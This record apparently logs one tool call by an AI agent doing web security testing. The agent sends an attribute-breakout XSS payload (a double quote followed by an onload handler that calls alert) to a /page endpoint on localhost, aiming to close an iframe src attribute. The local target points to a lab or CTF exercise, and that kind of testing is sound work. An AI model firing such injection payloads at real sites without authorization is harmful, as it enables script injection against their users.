# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试 /page 的 url 参数双引号是否被过滤，尝试闭合 iframe 的 src 属性触发 XSS。

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s","directly_call_identifier":"test_quote_escape_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"onload","method":"GET","query-params":"url=\" onload=\"alert('XSS')","timeout":10,"url":"http://127.0.0.1:32867/page"},"human_readable_thought":"测试 /page 的 url 参数双引号是否被过滤，尝试闭合 iframe 的 src 属性触发 XSS。","identifier":"test_quote_escape","next_movements":[{"id":"test_quote_escape_payload","op":"doing"}]}
```

